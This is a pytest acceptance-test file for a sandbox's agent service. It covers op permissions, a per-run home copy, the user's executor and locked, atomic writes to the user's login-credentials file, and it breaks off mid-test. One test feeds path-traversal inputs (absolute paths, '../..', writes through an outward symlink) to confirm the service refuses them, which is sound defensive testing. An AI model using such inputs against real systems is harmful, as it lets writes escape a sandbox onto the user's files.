"""Acceptance tests of REQUIREMENTS.md › Services › The agent service (AGS-01..AGS-06, AGS-08, AGS-13), SECURITY.md's
AGS-10, and the service-wide requirements as they hold of the agent service (SVC-02, SVC-10, SVC-15,
SVC-27, SVC-31, SVC-36, SVC-37).

Its daemon started as its container starts it (src/services/agent/service.json's command, its directory
`agent`) and spoken to on its socket as any client would (acceptance/services.py); and a run end to
end (conftest.py's `cred`) whose agent (`mine`, conftest.py's) asks for the run's home copy through the
agent interface's helpers (`run.agent_home()`, `agent_home_copy`, `agent_home_put`,
`agent_home_remove`, `agent_home_prune`) and logs what each answered; the copy is then looked at where
AGS-02 puts it, `$HOME/.local/state/claude-sandbox/agent/homes/mine/<RUN_ID>`.

What the service needs of the user's own files it asks of the user's executor (USR-04): the test plays it where it is to be seen that the service
opens none of them itself (services.py's Executor, whose jobs it has run after all: Carried), else the real one runs. The lock of the user's login file is
the stream op `login_lock {path}` (ARCHITECTURE.md, The credential proxy), the write `agent_login_put`."""
import fcntl
import json
import os
import shutil
import stat
import threading
import time
from pathlib import Path

import pytest

from acceptance import real_docker
from acceptance.services import (agent_files, AGENT, ENVIRONMENT, EXECUTOR_UNIT, SANDBOX, STATE, Carried, Executor, Processes, UsersExecutor, address_of, ask, close_run, greeted, holds,
                                 manifest_file, open_run, token, until)

pytestmark = pytest.mark.skipif(os.getuid() == 0, reason="the services run as a user that is not root")

KINDS = {"bad_request", "unknown_op", "refused", "not_found", "conflict", "too_large", "timeout", "failed"}
SAMPLE = {"string": "a", "integer": 60, "number": 1, "boolean": False, "object": {}, "array": [], "null": None}
RUNS = ("open_run", "close_run", "forget_run")
CLOSED, OPEN = "0f0f0f-00000000", "0a1b2c-1a2b3c4d"


def ok(said, what=""):
    assert isinstance(said, dict) and set(said) == {"ok"}, f"{what}: {said}"
    return said["ok"]


def error(said, kind=None):
    assert isinstance(said, dict) and set(said) == {"error"}, f"not an error answer: {said}"
    err = said["error"]
    assert isinstance(err, dict) and err.get("kind") in KINDS and isinstance(err.get("message"), str), said
    if kind is not None:
        assert err["kind"] == kind, f"expected the kind {kind}: {said}"
    return err


def up(d):
    assert d.proc is not None, f"SVC-02: {manifest_file(AGENT[0])} is missing: no agent service to ask"
    return d


def hello(d) -> dict:
    with up(d).wire() as w:
        return ok(w.call("hello"), "hello")


# --- SVC-02, SVC-10, SVC-15, AGS-01: the daemon and its ops ---------------------------------------------

def test_SVC_15_AGS_01_hello_names_the_agent_service_whose_ops_answer_a_plugin_or_the_agent_of_a_run(agent_service):
    """SVC-15: hello names the service (agent) and the wire's version; AGS-01: each of its ops but the driver's (its
    runs, and what it asks of the agents themselves, AGS-11) and the job executors' is for a plugin or the agent of a run,
    never a polling job's or a run's container's."""
    said = hello(agent_service)
    assert said.get("service") == "agent" and said.get("v") == 2, said
    ops = said["ops"]
    drivers = {*RUNS, "hold_run", "signed_in", "sign_in", "sign_in_code", "suggest", "models"}
    assert drivers <= set(ops), f"SVC-34, SVC-36, SVC-76, AGS-11: missing {sorted(drivers - set(ops))}"
    for name in drivers:
        assert ops[name]["callers"] == ["driver"], (name, ops[name])
    rest = {n: op for n, op in ops.items() if n not in drivers | {"hello", "ping", "jobs", "job"}}
    assert rest, f"AGS-01: no op but the driver's: {sorted(ops)}"
    for name, op in rest.items():
        assert set(op["callers"]) <= {"plugin", "agent"}, f"AGS-01: {name} callable by {op['callers']}"


@pytest.mark.parametrize("identity", [f"agent:mine@{CLOSED}", f"plugin:giver@{CLOSED}"])
def test_AGS_01_SVC_31_a_caller_of_a_run_not_open_is_refused_each_op_naming_caller_and_op(agent_service, identity):
    """AGS-01, SVC-31: a token of a run that is not open on the agent service: each op for a run's
    plugins and agent refused (refused), naming the caller and the op."""
    ops = hello(agent_service)["ops"]
    kind = identity.split(":")[0]
    for name, op in ops.items():
        if name in ("hello", "ping") or kind not in op["callers"]:  # they answer every caller (SVC-15, SVC-16)
            continue
        args = {a: SAMPLE[d["type"]] for a, d in (op.get("args") or {}).items() if d.get("required")}
        err = error(ask(agent_service.home, name, args, identity, name=AGENT[1]), "refused")
        assert identity in err["message"] and name in err["message"], (name, err)


# --- a run end to end: the agent's home copy ------------------------------------------------------------

COMMON = '''
import json, os, sys, time

def log(**what):
    with open(os.environ["LOG"], "a") as f:
        f.write(json.dumps({"pid": os.getpid(), "time": time.time(), **what}) + "\\n")

def tried(fn):
    try:
        return {"ok": fn()}
    except Exception as e:
        return {"kind": getattr(e, "kind", None), "text": f"{type(e).__name__}: {e}"}
'''

HOME_OPS = COMMON + '''
def register(api):
    api.on_home(home)

def home(run):
    got = {"home": tried(lambda: run.agent_home())}
    got["again"] = tried(lambda: run.agent_home())
    if "ok" in got["home"]:
        run.pass_volume(got["home"]["ok"], "/home/node/.mine")
        path = os.path.join(os.environ["HOME"], ".local/state/claude-sandbox/agent/homes/mine", run.env["RUN_ID"])  # RTM-13
        got["kept_before"] = sorted(os.listdir(path)) if os.path.isdir(path) else None
        old = os.path.join(path, "notes/a.txt")
        got["note_before"] = open(old).read() if os.path.isfile(old) else None
    if os.environ.get("ONLY_LOOK"):
        log(what="home", **got)
        return
    got["put_old"] = tried(lambda: run.agent_home_put("cfg/old.txt", "old"))
    got["copy"] = tried(lambda: run.agent_home_copy(os.environ["USER_SRC"], "cfg", ["skip-me"]))
    got["put"] = tried(lambda: run.agent_home_put("notes/a.txt", "note a"))
    got["put_drop"] = tried(lambda: run.agent_home_put("drop.txt", "drop"))
    got["put_b"] = tried(lambda: run.agent_home_put("notes/b.txt", "b"))
    got["remove"] = tried(lambda: run.agent_home_remove("notes/b.txt"))
    got["remove_none"] = tried(lambda: run.agent_home_remove("notes/never.txt"))
    got["prune"] = tried(lambda: run.agent_home_prune(["cfg", "notes"]))
    log(what="home", **got)
'''


def home_copy(sb, agent="mine") -> Path:
    """AGS-02: where the agent service keeps the run's home copy."""
    return sb.home / STATE / "agent/homes" / agent / sb.env["RUN_ID"]


def user_source(sb) -> Path:
    """A path of the user's to copy: a file (0640, an old mtime), a directory (0750) with a file, a
    link (relative, to the file), and a name to leave out."""
    src = sb.tmp / "user-src"
    if src.exists():
        shutil.rmtree(src)
    (src / "sub").mkdir(parents=True)
    (src / "file.txt").write_text("the user's file")
    (src / "file.txt").chmod(0o640)
    os.utime(src / "file.txt", (1_600_000_000, 1_600_000_000))
    (src / "sub/deep.txt").write_text("deep")
    (src / "sub").chmod(0o750)
    (src / "link").symlink_to("file.txt")
    (src / "skip-me").write_text("left out")
    return src


def logged(done, what="home"):
    found = [e for e in done.log if e.get("what") == what]
    assert found, f"the agent's hook never ran:\n{done.said}"
    return found[-1]


def answered(got, what):
    assert "ok" in got[what], f"AGS-02..AGS-04: the agent service's helper ({what}) failed: {got[what]}"
    return got[what]["ok"]


def service_run(sb):
    import hashlib
    key = os.path.realpath(sb.cwd)
    return f"{sb.env['RUN_ID']}-{hashlib.sha256(key.encode()).hexdigest()[:8]}"


def test_AGS_02_AGS_03_AGS_04_the_agents_home_copy_is_made_copied_into_put_removed_and_pruned(cred, mine):
    """AGS-02: run.agent_home() makes the run's copy, a volume of the runtime port, `home/mine/<RUN_ID>` (the same again), at
    agent/homes/mine/<RUN_ID> (0700, RTM-13), which the agent mounts with pass_volume (PLG-71); AGS-03: agent_home_copy copies a path of the user's
    as cp -a does (a link as a link, a directory with all it holds, modes and times kept), leaving out
    the names `exclude` lists and replacing what the target held; AGS-04: agent_home_put puts a file,
    agent_home_remove removes one (one never put: nothing changes), agent_home_prune keeps only the
    names it lists."""
    mine(HOME_OPS)
    src = user_source(cred.sb)
    done = cred.ok(cred(config=mine.config, USER_SRC=str(src)))
    got = logged(done)
    copy = home_copy(cred.sb)
    volume = f"home/mine/{cred.sb.env['RUN_ID']}"
    assert answered(got, "home") == volume, f"AGS-02: the home copy is {got['home']}, not the volume {volume}"
    assert answered(got, "again") == volume
    assert copy.is_dir() and stat.S_IMODE(copy.stat().st_mode) == 0o700, f"AGS-02: {copy}"
    assert f"{copy}:/home/node/.mine" in " ".join(done.seen.get("binds", [])), done.seen.get("binds")
    for what in ("put_old", "copy", "put", "put_drop", "put_b", "remove", "remove_none", "prune"):
        answered(got, what)
    cfg = copy / "cfg"
    assert (cfg / "file.txt").read_text() == "the user's file"
    assert stat.S_IMODE((cfg / "file.txt").stat().st_mode) == 0o640, "AGS-03: the file's mode"
    assert int((cfg / "file.txt").stat().st_mtime) == 1_600_000_000, "AGS-03: the file's time"
    assert stat.S_IMODE((cfg / "sub").stat().st_mode) == 0o750 and (cfg / "sub/deep.txt").read_text() == "deep"
    assert (cfg / "link").is_symlink() and os.readlink(cfg / "link") == "file.txt", "AGS-03: the link"
    assert not (cfg / "skip-me").exists(), "AGS-03: an excluded name was copied"
    assert not (cfg / "old.txt").exists(), "AGS-03: what the target held was not replaced"
    assert (copy / "notes/a.txt").read_text() == "note a", "AGS-04: agent_home_put"
    assert not (copy / "notes/b.txt").exists(), "AGS-04: agent_home_remove"
    assert not (copy / "drop.txt").exists(), "AGS-04: agent_home_prune kept a name it was not given"
    assert sorted(p.name for p in copy.iterdir()) == ["cfg", "notes"], sorted(p.name for p in copy.iterdir())


ESCAPES = COMMON + '''
def register(api):
    api.on_home(home)

def home(run):
    got = {"home": tried(lambda: run.agent_home())}
    got["linked"] = tried(lambda: run.agent_home_copy(os.environ["USER_SRC"], "linked", []))
    outside = os.environ["OUTSIDE"]
    got["absolute"] = tried(lambda: run.agent_home_put(os.path.join(outside, "abs.txt"), "pwned"))
    got["dotdot"] = tried(lambda: run.agent_home_put("a/../../escaped.txt", "pwned"))
    got["through_put"] = tried(lambda: run.agent_home_put("linked/out/through.txt", "pwned"))
    got["through_copy"] = tried(lambda: run.agent_home_copy(os.environ["USER_SRC"], "linked/out/copied", []))
    got["through_remove"] = tried(lambda: run.agent_home_remove("linked/out/victim.txt"))
    got["copy_dotdot"] = tried(lambda: run.agent_home_copy(os.environ["USER_SRC"], "../escaped", []))
    if "ok" in got["home"]:  # the link as agent_home_copy left it, before the put below replaces it
        link = os.path.join(os.environ["HOME"], ".local/state/claude-sandbox/agent/homes/mine", run.env["RUN_ID"], "linked/out")
        got["linked_is_link"] = os.path.islink(link)
        got["linked_target"] = os.readlink(link) if os.path.islink(link) else None
    got["replace_link"] = tried(lambda: run.agent_home_put("linked/out", "now a file"))
    log(what="home", **got)
'''


def test_AGS_10_a_path_absolute_with_dotdot_or_through_a_link_in_the_copy_is_refused_writing_nothing(cred, mine):
    """AGS-10 (SECURITY.md): agent_home_put, agent_home_copy and agent_home_remove given an absolute
    path, one with `..`, or one through a link inside the copy (a link out of it the agent's copy left
    there): each refused (bad_request), nothing written or removed outside the copy; the link itself,
    put over, is replaced by a file, never written through."""
    mine(ESCAPES)
    outside = cred.sb.tmp / "outside"
    outside.mkdir()
    (outside / "victim.txt").write_text("untouched")
    src = cred.sb.tmp / "linking-src"
    src.mkdir()
    (src / "out").symlink_to(outside)
    done = cred.ok(cred(config=mine.config, USER_SRC=str(src), OUTSIDE=str(outside)))
    got = logged(done)
    answered(got, "home")
    answered(got, "linked")
    copy = home_copy(cred.sb)
    assert got.get("linked_is_link") is True and got.get("linked_target") == str(outside), \
        f"AGS-03: the link was not copied as a link (seen by the hook, before it is replaced): {got.get('linked_target')}"
    for what in ("absolute", "dotdot", "through_put", "through_copy", "through_remove", "copy_dotdot"):
        assert got[what].get("kind") == "bad_request", f"AGS-10: {what} was not refused as a bad request: {got[what]}"
    assert sorted(p.name for p in outside.iterdir()) == ["victim.txt"], f"AGS-10: written outside: {list(outside.iterdir())}"
    assert (outside / "victim.txt").read_text() == "untouched"
    assert not list(cred.sb.tmp.rglob("escaped*")) and not list(copy.parent.rglob("escaped*")), "AGS-10: escaped"
    answered(got, "replace_link")
    assert not (copy / "linked/out").is_symlink() and (copy / "linked/out").read_text() == "now a file", \
        "AGS-10: the link put over was not replaced by a file"


def test_AGS_05_SVC_36_forget_run_removes_the_runs_home_copy_and_keeps_another_runs(cred, mine):
    """AGS-05, SVC-36: the run over, its home copy is kept (AGS-06); the driver's forget_run (the run
    deleted for good) removes it, another run's copy kept."""
    mine(HOME_OPS)
    src = user_source(cred.sb)
    cred.ok(cred(config=mine.config, USER_SRC=str(src)))
    first = home_copy(cred.sb)
    assert (first / "notes/a.txt").is_file(), f"AGS-02, AGS-06: no home copy kept at {first}"
    run = service_run(cred.sb)
    cred.sb.env["RUN_ID"] = "0d1e2f"
    cred.ok(cred(config=mine.config, USER_SRC=str(src)))
    other = home_copy(cred.sb)
    assert (other / "notes/a.txt").is_file()
    ok(ask(cred.sb.home, "forget_run", {"run": run}, name=AGENT[1]), "forget_run")
    assert not first.exists(), f"AGS-05: {first} is still there"
    assert (other / "notes/a.txt").read_text() == "note a", "AGS-05: another run's copy went too"


def test_AGS_06_a_runs_home_copy_outlasts_its_close_and_the_daemons_restart_and_is_there_on_its_resume(cred, mine):
    """AGS-06: the run over and the agent service's daemon started again: the run resumed (its RUN_ID
    again), agent_home() answers the same copy, with what the first start put in it."""
    mine(HOME_OPS)
    src = user_source(cred.sb)
    cred.ok(cred(config=mine.config, USER_SRC=str(src)))
    assert cred.service is not None and cred.service.agent is not None, \
        f"SVC-02: no agent service's daemon in this checkout ({manifest_file(AGENT[0])})"
    cred.service.agent.kill()
    cred.service.agent.start()
    done = cred.ok(cred(config=mine.config, USER_SRC=str(src), ONLY_LOOK="1"))
    got = logged(done)
    assert answered(got, "home") == f"home/mine/{cred.sb.env['RUN_ID']}"
    assert got["note_before"] == "note a", f"AGS-06: the copy's files went: {got.get('kept_before')}"


AUTH_PLUGIN = COMMON + '''
def register(api):
    api.on_start(start)

def start(run):
    if os.environ.get("GIVE_AUTH"):
        run.agent_auth_provide()
    log(what="plugin", spec=tried(lambda: run.agent_home_spec()))
'''

AUTH_AGENT = COMMON + '''
def register(api):
    api.on_home(home)
    api.on_start(lambda run: log(what="agent", provided=tried(lambda: run.agent_auth_provided())))

def home(run):
    got = tried(lambda: run.agent_home())
    if "ok" in got:
        run.pass_volume(got["ok"], "/home/node/.mine")
    log(what="home", home=got)
'''


def test_AGS_01_what_a_plugin_says_for_the_agent_and_the_agents_home_are_answered_within_the_run(cred, mine):
    """AGS-01: a plugin's agent_auth_provide is what the agent's agent_auth_provided answers in that
    run, and not in the next one; the agent's home as handed (its home copy, mounted) is what a plugin's
    agent_home_spec answers."""
    mine(AUTH_AGENT)
    cred.plugin("giver", AUTH_PLUGIN, priority=10)
    done = cred.ok(cred("giver", config=mine.config, GIVE_AUTH="1"))
    home = answered(logged(done, "home"), "home")
    assert logged(done, "agent")["provided"] == {"ok": True}, logged(done, "agent")
    spec = logged(done, "plugin")["spec"]
    assert "ok" in spec and any(home in e and "/home/node/.mine" in e for e in spec["ok"]), \
        f"AGS-01: the agent's home as handed is not what agent_home_spec answers: {spec}"
    cred.sb.env["RUN_ID"] = "0d1e2f"
    done = cred.ok(cred("giver", config=mine.config))
    assert logged(done, "agent")["provided"] == {"ok": False}, "AGS-01: another run's word was answered"


# --- AGS-03, USR-04: a path of the user's, read by the user's executor --------------------------------------------

MINE = f"agent:claude@{OPEN}"


@pytest.fixture
def opened(agent_service, tmp_path):
    """The agent service with the run OPEN open on it, handed claude's own `userFiles` and the test's directory (USR-17): its home."""
    home = up(agent_service).home
    ok(open_run(home, OPEN, {"HOME": str(home), "RUN_ID": OPEN[:6]}, AGENT[1], **agent_files(home, (tmp_path, "directory", []))), "open_run")
    return agent_service.home


@pytest.fixture
def executor(home):
    """The user's executor, the real one, in `home`."""
    ex = UsersExecutor(home, {"PATH": os.environ["PATH"], "HOME": str(home)}).start()
    yield ex
    ex.stop()


class Asking(threading.Thread):
    """An op of the agent service as the run's agent, answered meanwhile: `.said`, None while there is no answer."""

    def __init__(self, home, op, identity=MINE, **args):
        super().__init__(daemon=True)
        self.asked, self.said = (home, op, args, identity, AGENT[1]), None
        self.start()

    def run(self):
        try:
            self.said = ask(*self.asked)
        except OSError as e:
            self.said = f"no answer: {e}"

    def answer(self, within: float = 40):
        self.join(within)
        assert self.said is not None, f"{self.asked[1]}: no answer within {within:g} s"
        return self.said


def made_source(src: Path) -> Path:
    (src / "sub").mkdir(parents=True)
    (src / "file.txt").write_text("the user's file")
    (src / "file.txt").chmod(0o640)
    os.utime(src / "file.txt", (1_600_000_000, 1_600_000_000))
    (src / "sub/deep.txt").write_text("deep")
    (src / "sub").chmod(0o750)
    (src / "link").symlink_to("file.txt")
    (src / ".credentials.json").write_text("left out")
    return src


def test_AGS_03_USR_04_the_service_has_the_users_executor_read_the_path_and_opens_nothing_itself(opened, tmp_path):
    """AGS-03, USR-04, SVC-41: the agent asks for a copy of a directory that is not there: the service has the user's executor do a job
    `user-tree` for it, with the path and the names to leave out, no token and no environment; the directory is made only for that job, and gone before its
    answer is told: it is in the run's home copy all the same, a link as a link, with its modes and times, in place of what the target held, which stayed
    until then."""
    src = tmp_path / "claude home"
    copy = opened / STATE / "agent/homes/claude" / OPEN[:6]
    ok(ask(opened, "agent_home_put", {"path": "cfg/old.txt", "data": "old"}, MINE, AGENT[1]))
    with Executor(opened, AGENT[1]) as played:
        asking = Asking(opened, "agent_home_copy", source=str(src), target="cfg", exclude=[".credentials.json"])
        assert until(lambda: played.events.qsize() or asking.said, 20, 0.05)
        assert asking.said is None, f"USR-04: answered without a job of the user's executor: {asking.said}"
        job = played.job()
        assert (job["kind"], job["args"]) == ("user-tree", [str(src), ".credentials.json"]), f"AGS-03: {job['kind']} {job['args']}"
        assert job["tokens"] == {} and job.get("env") is None and job.get("timeout") == 600, job
        made_source(src)
        assert (copy / "cfg/old.txt").read_text() == "old", "AGS-03: what the target held went before the copy was there"
        carried = Carried(played, job)
        assert carried.over() == 0
        shutil.rmtree(src)
        ok(asking.answer(), "AGS-03: agent_home_copy")
    cfg = copy / "cfg"
    assert sorted(p.name for p in cfg.iterdir()) == ["file.txt", "link", "sub"], sorted(cfg.iterdir())
    assert cfg.joinpath("file.txt").read_text() == "the user's file" and stat.S_IMODE((cfg / "file.txt").stat().st_mode) == 0o640
    assert int((cfg / "file.txt").stat().st_mtime) == 1_600_000_000 and stat.S_IMODE((cfg / "sub").stat().st_mode) == 0o750
    assert os.readlink(cfg / "link") == "file.txt" and (cfg / "sub/deep.txt").read_text() == "deep"
    assert sorted(p.name for p in copy.iterdir()) == ["cfg"], f"AGS-03: something is left beside the copy: {sorted(copy.iterdir())}"


@pytest.mark.parametrize("how, kind", [("fails", "failed"), ("too-large", "too_large"), ("goes", "failed")])
def test_AGS_03_a_copy_that_does_not_come_whole_leaves_the_target_as_it_was(opened, tmp_path, how, kind):
    """AGS-03, SVC-43, SVC-46, JOB-07: the job ends without the whole directory (it fails half way; it is killed as too large; its executor goes): the
    agent is told so, with that kind, and the run's home copy holds what it held, and nothing of the half."""
    src = made_source(tmp_path / "src")
    copy = opened / STATE / "agent/homes/claude" / OPEN[:6]
    ok(ask(opened, "agent_home_put", {"path": "cfg/old.txt", "data": "old"}, MINE, AGENT[1]))
    played = Executor(opened, AGENT[1]).ok()
    try:
        asking = Asking(opened, "agent_home_copy", source=str(src), target="cfg", exclude=[])
        assert until(lambda: played.events.qsize() or asking.said, 20, 0.05) and asking.said is None, f"USR-04: {asking.said}"
        job = played.job()
        import base64
        import subprocess
        from acceptance.services import job_command
        whole = subprocess.run([*job_command(), job["kind"], *job["args"]], env={"PATH": os.environ["PATH"], "HOME": str(opened)}, capture_output=True).stdout
        played.tell(job, out=base64.b64encode(whole[:len(whole) // 3]).decode())
        if how == "fails":
            played.tell(job, err=base64.b64encode(b"the disk is gone\n").decode())
            played.tell(job, exit=1, last=True)
        elif how == "too-large":
            played.tell(job, error={"kind": "too_large", "message": "the job answered more than 4 GiB, and was killed"}, last=True)
        else:
            played.close()
        err = error(asking.answer(), kind)
        assert how != "fails" or "the disk is gone" in err["message"], err
    finally:
        played.close()
    assert (copy / "cfg/old.txt").read_text() == "old" and sorted(p.name for p in (copy / "cfg").iterdir()) == ["old.txt"], list((copy / "cfg").iterdir())
    assert sorted(p.name for p in copy.iterdir()) == ["cfg"], f"AGS-03: something of the half is left: {sorted(copy.iterdir())}"


def test_AGS_03_a_file_and_a_link_are_copied_as_they_are_and_nothing_without_the_users_executor(opened, executor, tmp_path):
    """AGS-03: with the user's executor there, a path that is a file, and one that is a link (to a directory), are copied as `cp -a` copies them; USR-04,
    JOB-06: with none, a file the service's user could read is not copied: `failed`, naming the executor's unit."""
    src = made_source(tmp_path / "src")
    (tmp_path / "to-src").symlink_to(src)
    copy = opened / STATE / "agent/homes/claude" / OPEN[:6]
    for source, target in ((src / "file.txt", "one.txt"), (tmp_path / "to-src", "a-link")):
        ok(ask(opened, "agent_home_copy", {"source": str(source), "target": target, "exclude": []}, MINE, AGENT[1]), f"AGS-03: {source.name}")
    assert (copy / "one.txt").read_text() == "the user's file" and stat.S_IMODE((copy / "one.txt").stat().st_mode) == 0o640
    assert int((copy / "one.txt").stat().st_mtime) == 1_600_000_000, "AGS-03: the file's time"
    assert (copy / "a-link").is_symlink() and os.readlink(copy / "a-link") == str(src), "AGS-03: a link is not copied as a link"
    executor.stop()

    def asked():
        """The answer, or None where the service had not noticed yet that the executor is gone and handed it the job (JOB-07)."""
        said = Asking(opened, "agent_home_copy", source=str(src / "file.txt"), target="two.txt", exclude=[]).answer()
        return None if "may have been carried out" in error(said, "failed")["message"] else said
    said = until(asked, 10)
    assert EXECUTOR_UNIT in error(said, "failed")["message"], said
    assert not (copy / "two.txt").exists(), "USR-04: the service read the user's file itself"


# --- AGS-08, AGS-13: the user's login file ----------------------------------------------------------------------------

def login_file(home, **keys) -> Path:
    """The user's login file with `keys`."""
    file = Path(home) / ".claude/.credentials.json"
    file.parent.mkdir(exist_ok=True)
    file.write_text(json.dumps(keys, indent=2))
    file.chmod(0o600)
    return file


def free(folder: Path) -> bool:
    """Whether nobody holds the lock (flock) on the directory."""
    fd = os.open(folder, os.O_RDONLY)
    try:
        fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)
        return True
    except BlockingIOError:
        return False
    finally:
        os.close(fd)


class Lock(threading.Thread):
    """`login_lock {path}` as the agent of a run: a stream, held until `.let_go()`: `.first` its answer, None while there is none (`{"ok": {"file": <the file's
    text, or null>, "version": …}}`, ARCHITECTURE.md, The lock of a refreshed login); `.file` what the file held, "" where there is none; `.version`."""

    def __init__(self, home, file, identity=MINE):
        super().__init__(daemon=True)
        self.first = None
        self.wire = greeted(address_of(home, AGENT[1]), token(home, identity), 60)
        self.wire.send(self.wire.request("login_lock", {"path": str(file)}))
        self.start()

    def run(self):
        try:
            self.first = self.wire.recv()
        except (OSError, ValueError, AssertionError) as e:
            self.first = {"lost": str(e)}

    def got(self, within: float = 30) -> "Lock":
        assert until(lambda: self.first is not None, within, 0.02), "AGS-13: no answer to login_lock"
        assert "ok" in self.first, f"AGS-13: login_lock answered {self.first}"
        assert isinstance(self.first["ok"], dict) and set(self.first["ok"]) == {"file", "version"}, "AGS-13: login_lock answers the file and its version"
        return self

    @property
    def file(self) -> str:
        return self.first["ok"]["file"] or ""

    @property
    def version(self):
        return self.first["ok"]["version"]

    def let_go(self) -> None:
        self.wire.close()


def put(home, file, key, value, entry=None, identity=MINE):
    """`agent_login_put {path, key, value, entry?}` as the agent of a run."""
    return ask(home, "agent_login_put", {"path": str(file), "key": key, "value": value, **({"entry": entry} if entry is not None else {})}, identity, AGENT[1])


def test_AGS_13_the_lock_is_a_stream_an_agent_of_a_run_may_ask_for(agent_service):
    """AGS-13, SVC-27: `login_lock`, a stream with the file's `path`, is for the agent of a run alone, as the write is (AGS-08)."""
    ops = hello(agent_service)["ops"]
    assert "login_lock" in ops, f"AGS-13: the agent service has no op login_lock: {sorted(ops)}"
    assert ops["login_lock"]["stream"] is True and ops["login_lock"]["args"] == {"path": {"type": "string", "required": True}}, ops["login_lock"]
    assert ops["login_lock"]["callers"] == ops["agent_login_put"]["callers"] == ["agent"]
    taken = {n: (a["type"], a["required"]) for n, a in ops["agent_login_put"]["args"].items()}
    assert taken == {"path": ("string", True), "key": ("string", True), "value": ("object", True), "entry": ("string", False)}, f"AGS-08: {taken}"


def test_AGS_13_USR_09_the_lock_and_the_write_answer_the_files_version(opened, executor):
    """AGS-13, AGS-08, USR-09: `login_lock` answers the file as it was read and its version, `agent_login_put` the version of the file it wrote, which is what the next one to have
    the lock is answered with, and is another than before; where there is no file, both are null."""
    file = login_file(opened, other=1)
    first = Lock(opened, file).got()
    assert first.first["ok"]["file"] == file.read_text() and first.version is not None, first.first
    said = ok(put(opened, file, "claudeAiOauth", {"accessToken": "x"}), "AGS-08: agent_login_put")
    assert isinstance(said, dict) and set(said) == {"version"} and said["version"] not in (None, first.version), f"AGS-08: a write is answered {said}"
    first.let_go()
    second = Lock(opened, file).got()
    assert second.version == said["version"], "USR-09: the version the write was answered with is not the file's"
    file.unlink()
    second.let_go()
    third = Lock(opened, file).got()
    assert third.first["ok"] == {"file": None, "version": None}, f"AGS-13: there is no file: {third.first}"
    third.let_go()


def test_AGS_13_one_provider_at_a_time_has_the_lock_and_the_next_the_file_as_it_is_then(opened, executor):
    """AGS-13: the first of two runs' providers is answered with the login file, its directory locked (flock) for everyone; the second, and the user's own
    CLI, wait as long as the first holds its stream; it writes the refreshed login, which leaves the lock with it, and lets go: the second is
    answered with the refreshed login, and has the lock; it lets go: nobody has."""
    file = login_file(opened, claudeAiOauth={"accessToken": "the-lapsed-login"}, other={"a": 1})
    ok(open_run(opened, "0d1e2f-5e6f7a8b", {"HOME": str(opened), "RUN_ID": "0d1e2f"}, AGENT[1], **agent_files(opened)))
    first = Lock(opened, file).got()
    assert "the-lapsed-login" in first.file, f"AGS-13: the file as read under the lock is not the answer: {first.first}"
    assert not free(file.parent), "AGS-13: answered without the lock on the file's directory"
    second = Lock(opened, file, "agent:claude@0d1e2f-5e6f7a8b")
    time.sleep(1.5)
    assert second.first is None, "AGS-13: two providers have the lock at once"
    ok(put(opened, file, "claudeAiOauth", {"accessToken": "the-fresh-login"}), "AGS-08: agent_login_put")
    assert not free(file.parent) and second.first is None, "AGS-13: the lock went with the write, before its stream ended"
    first.let_go()
    second.got()
    assert "the-fresh-login" in second.file and "the-lapsed-login" not in second.file, f"AGS-13: not the file as it is now: {second.first}"
    assert not free(file.parent)
    second.let_go()
    assert until(lambda: free(file.parent), 10, 0.05), "AGS-13: the lock outlives its stream"


def test_AGS_13_the_lock_is_waited_for_while_the_users_own_cli_has_it_and_a_provider_that_went_leaves_none(opened, executor):
    """AGS-13: the user's own CLI holds the lock (flock) on the directory: a provider's `login_lock` is not answered meanwhile; that provider killed (its
    connection gone) as it waits, another waits on; the lock let go, the second has it, with what the CLI wrote, and once it is done nothing holds the lock:
    the one that went took none."""
    file = login_file(opened, claudeAiOauth={"accessToken": "the-lapsed-login"})
    theirs = os.open(file.parent, os.O_RDONLY)
    try:
        fcntl.flock(theirs, fcntl.LOCK_EX)
        gone, waits = Lock(opened, file), Lock(opened, file)
        time.sleep(1.5)
        assert gone.first is None and waits.first is None, f"AGS-13: answered while another holds the lock: {gone.first} {waits.first}"
        gone.let_go()
        login_file(opened, claudeAiOauth={"accessToken": "refreshed-by-the-cli"})
    finally:
        os.close(theirs)
    waits.got()
    assert "refreshed-by-the-cli" in waits.file, waits.first
    waits.let_go()
    assert until(lambda: free(file.parent), 10, 0.05), "AGS-13: a provider that went while it waited holds the lock"
    time.sleep(1)
    assert free(file.parent), "AGS-13: a provider that went while it waited got the lock after all"


@pytest.mark.parametrize("ends", ["the-run-closes", "the-service-is-killed"])
def test_AGS_13_however_the_stream_ends_the_lock_goes(opened, executor, agent_service, ends):
    """AGS-13: the run closes, or the agent service is killed, while a provider holds the lock: it is free within seconds."""
    file = login_file(opened, claudeAiOauth={"accessToken": "a-login"})
    Lock(opened, file).got()
    assert not free(file.parent)
    if ends == "the-run-closes":
        ok(close_run(opened, OPEN, AGENT[1]))
    else:
        agent_service.kill()
    assert until(lambda: free(file.parent), 15, 0.05), f"AGS-13: {ends.replace('-', ' ')}, and the lock is still held"


def test_AGS_08_the_write_replaces_the_file_atomically_keeping_its_other_keys_and_only_under_the_lock(opened, executor):
    """AGS-08: under the lock its provider holds, the login is written: whoever reads the file meanwhile finds it whole, the one before or the new one (another
    inode, renamed over it), readable by the user alone, its other keys and an entry's neighbours kept, nothing left beside it. AGS-13: of a provider that
    does not hold the lock, or while another run's does, nothing is written."""
    ok(open_run(opened, "0d1e2f-5e6f7a8b", {"HOME": str(opened), "RUN_ID": "0d1e2f"}, AGENT[1], **agent_files(opened)))
    file = login_file(opened, claudeAiOauth={"accessToken": "old" * 2000}, other={"a": 1}, mcpOAuth={"docs|1": {"accessToken": "kept"}})
    before = file.read_text()
    first = file.open()  # held open to the end: its inode's number is given to no later file meanwhile
    error(put(opened, file, "claudeAiOauth", {"accessToken": "without"}), "refused")
    lock = Lock(opened, file).got()
    said = put(opened, file, "claudeAiOauth", {"accessToken": "theirs"}, identity="agent:claude@0d1e2f-5e6f7a8b")
    error(said, "refused")
    said = put(opened, opened / ".claude/another.json", "claudeAiOauth", {"accessToken": "another file's"})
    error(said, "refused")
    assert file.read_text() == before and not (opened / ".claude/another.json").exists(), "AGS-08: written by a provider that does not hold the lock of that file"
    torn, over = [], threading.Event()

    def read():
        while not over.is_set():
            try:
                json.loads(file.read_text())
            except (OSError, ValueError) as e:
                torn.append(repr(e))
    reader = threading.Thread(target=read, daemon=True)
    reader.start()
    for n in range(10):
        ok(put(opened, file, "claudeAiOauth", {"accessToken": f"new-{n}" * 2000}), "AGS-08: agent_login_put")
